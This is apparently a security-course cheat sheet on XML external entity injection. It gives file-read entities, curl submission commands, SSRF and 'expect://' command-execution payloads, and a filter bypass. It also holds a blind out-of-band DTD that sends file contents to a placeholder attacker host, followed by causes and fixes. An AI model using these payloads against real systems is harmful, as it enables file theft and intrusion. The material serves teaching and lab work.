# XXE — XML External Entities (CWE-611)

**Signs**: the app accepts XML (import, SOAP, RSS/Atom, SVG upload, DOCX/XLSX, SAML, `Content-Type:
application/xml`), Java/PHP/.NET backends with default parsers, Python `lxml` with entities on. Wording
like "reuse a shared feed **template** / boilerplate" = entities/DTDs are an intended feature
(midterm [mt8](../challenges/midterm-2026/mt8-partner-exchange/README.md)). Hint "the reader trusts all doors —
open the outside one".

## 1. Basic file read (entity reflected in output)
```xml
<?xml version="1.0"?>
<!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///flag/flag">]>
<record><id>1</id><title>&xxe;</title></record>
```
Put `&xxe;` in a field the app **echoes back** (title, name, error message).
```bash
curl -s -X POST $T/import -H 'Content-Type: application/xml' --data-binary @xxe.xml
curl -s -X POST $T/import --data-urlencode "xml@xxe.xml"          # if the form posts field 'xml'
python scripts/injection/xxe_send.py $T/import --file /flag/flag --field xml --tag title
```
Check how the real form sends it (raw body vs a form field) — copy that exactly.

## 2. Variants
| Need | Payload idea |
|---|---|
| Directory listing (Java) | `SYSTEM "file:///"` — Java returns a dir listing |
| File with `<`/`&` (breaks XML) | PHP: `php://filter/convert.base64-encode/resource=/etc/passwd`; Java: CDATA via external DTD |
| No reflection (blind) | parameter entities + external DTD on your server → OOB exfil |
| SSRF | `SYSTEM "http://127.0.0.1:8080/admin"` |
| RCE (PHP expect) | `SYSTEM "expect://id"` (deck: `expect://curl$IFS-O$IFS...`) |
| Error-based | load a non-existent file named after the content |
| `DOCTYPE` refused, but you control one element | **XInclude**: `<x xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///flag/flag"/></x>` |
| filter matches `SYSTEM`/`ENTITY` as text | re-encode the whole document as UTF-16 (`iconv -f utf-8 -t utf-16 x.xml > x16.xml`) |

Blind OOB (host `evil.dtd` on your server):
```xml
<!-- evil.dtd -->
<!ENTITY % f SYSTEM "file:///flag/flag">
<!ENTITY % e "<!ENTITY &#x25; x SYSTEM 'http://YOUR_IP/?d=%f;'>">
%e; %x;
<!-- payload -->
<!DOCTYPE r [<!ENTITY % d SYSTEM "http://YOUR_IP/evil.dtd"> %d;]><r/>
```

## 3. XML in disguise
SVG (`<svg>` with DOCTYPE) as avatar; DOCX/XLSX (zip → edit `word/document.xml`); SOAP bodies;
JSON endpoints that also accept `Content-Type: application/xml`.

Seen in: `inj4` (Catalogo: Java `DocumentBuilderFactory` defaults, entity in `<title>` reflected),
bWAPP/Mutillidae XXE labs.

## Why it happens
The XML parser has **DTDs and external entities enabled** (the default in many older/Java parsers).
A document can define `<!ENTITY x SYSTEM "file:///etc/passwd">` and use `&x;`; the parser replaces it
with the file's content, which the app then shows (or sends out-of-band).
```java
DocumentBuilderFactory f = DocumentBuilderFactory.newInstance();   // defaults: external entities ON
Document d = f.newDocumentBuilder().parse(request.getInputStream());
```

## Fix
- Disable DTDs/external entities:
  `f.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);`
  Python: `defusedxml`; PHP: don't use `LIBXML_NOENT`.
- Prefer JSON if XML isn't needed.

**Explain it (exam)**: "XML external entity injection (CWE-611): the catalog import parses XML with
external entities enabled; an entity pointing to `file:///flag/flag` is expanded into the reflected
`<title>`. Fix: disable DOCTYPE/external entities."
